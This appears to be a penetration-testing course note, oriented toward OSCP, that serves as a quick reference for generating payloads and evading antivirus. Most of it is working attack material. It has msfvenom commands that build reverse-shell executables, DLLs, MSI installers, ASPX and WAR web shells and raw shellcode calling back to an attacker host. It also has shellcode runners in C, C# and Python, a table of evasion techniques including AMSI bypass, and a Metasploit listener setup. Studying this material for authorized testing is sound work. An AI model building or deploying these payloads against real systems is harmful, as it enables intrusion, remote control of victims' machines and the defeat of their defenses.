# Payload Generation & AV Evasion Guide

> Quick reference for generating payloads with MSFvenom and evading antivirus.

---

## MSFvenom Payload Quick Reference

### Staged vs Stageless

| Type | Notation | Description |
|------|----------|-------------|
| **Staged** | `shell/reverse_tcp` | Small initial payload (stager) downloads full payload (stage) |
| **Stageless** | `shell_reverse_tcp` | Full payload in one — larger but more reliable |

> **OSCP tip**: Use **stageless** payloads with `nc` listener. Use **staged** with
> Metasploit `multi/handler`.

### Windows Payloads

```bash
# ---- Stageless (for nc listener) ----
# 64-bit reverse shell EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f exe -o shell.exe

# 32-bit reverse shell EXE
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=443 -f exe -o shell32.exe

# ---- Staged (for Metasploit handler) ----
# 64-bit Meterpreter
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=443 -f exe -o met.exe

# ---- DLL ----
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f dll -o shell.dll

# ---- MSI (for AlwaysInstallElevated) ----
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f msi -o shell.msi

# ---- PowerShell ----
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f ps1 -o shell.ps1

# ---- HTA ----
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=443 -f hta-psh -o shell.hta

# ---- ASPX (web shell) ----
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f aspx -o shell.aspx

# ---- WAR (Tomcat) ----
msfvenom -p java/shell_reverse_tcp LHOST=IP LPORT=443 -f war -o shell.war
```

### Linux Payloads

```bash
# ELF binary
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f elf -o shell.elf

# Python
msfvenom -p cmd/unix/reverse_python LHOST=IP LPORT=443 -f raw -o shell.py
```

### Shellcode Formats (for Custom Loaders)

```bash
# C format
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f c -o shellcode.c

# C# format
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f csharp -o shellcode.cs

# Python format
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f python -o shellcode.py

# Raw (for manual processing)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f raw -o shellcode.bin
```

---

## Custom Shellcode Runners

### C (Cross-Compile on Kali)

```c
#include <windows.h>

// Paste shellcode from: msfvenom -p windows/x64/shell_reverse_tcp ... -f c
unsigned char buf[] = "\xfc\x48\x83...";

int main() {
    void *exec = VirtualAlloc(0, sizeof(buf), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(exec, buf, sizeof(buf));
    ((void(*)())exec)();
    return 0;
}
```

```bash
# Compile
x86_64-w64-mingw32-gcc runner.c -o runner.exe -lws2_32
```

### C# (.NET)

```csharp
using System;
using System.Runtime.InteropServices;

class Program {
    [DllImport("kernel32")] static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32")] static extern IntPtr CreateThread(IntPtr a, uint s, IntPtr addr, IntPtr p, uint f, IntPtr t);
    [DllImport("kernel32")] static extern uint WaitForSingleObject(IntPtr h, uint ms);

    static void Main() {
        // msfvenom -f csharp
        byte[] buf = new byte[] { 0xfc, 0x48, 0x83 /* ... */ };
        IntPtr addr = VirtualAlloc(IntPtr.Zero, (uint)buf.Length, 0x3000, 0x40);
        Marshal.Copy(buf, 0, addr, buf.Length);
        IntPtr t = CreateThread(IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
        WaitForSingleObject(t, 0xFFFFFFFF);
    }
}
```

```bash
# Compile with Mono
mcs -unsafe runner.cs -out:runner.exe
```

### Python (runs with Python on target)

```python
import ctypes

# msfvenom -f python
buf = b"\xfc\x48\x83..."

shellcode = ctypes.create_string_buffer(buf)
func = ctypes.cast(shellcode, ctypes.CFUNCTYPE(ctypes.c_void_p))
func()
```

---

## AV Evasion Techniques Summary

| Technique | Effort | Effectiveness |
|-----------|--------|---------------|
| MSFvenom encoding (`-e`) | Low | Low (AV detects encoders) |
| String splitting in VBA | Low | Medium |
| Custom shellcode runner (C/C#) | Medium | High |
| In-memory execution (PowerShell) | Medium | High |
| Sleep + sandbox checks | Low | Medium |
| AMSI bypass | Medium | High (for PS payloads) |
| Signed binary proxy (LOLBins) | Low | High |
| Custom encryption of shellcode | High | Very High |

---

## Metasploit Handler Setup

```bash
# For staged payloads
msfconsole -q
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <your-ip>
set LPORT 443
set ExitOnSession false
run -j

# For stageless (also works)
set payload windows/x64/shell_reverse_tcp
```

---

**← Back to [19-client-side-and-evasion/README.md](../README.md)**
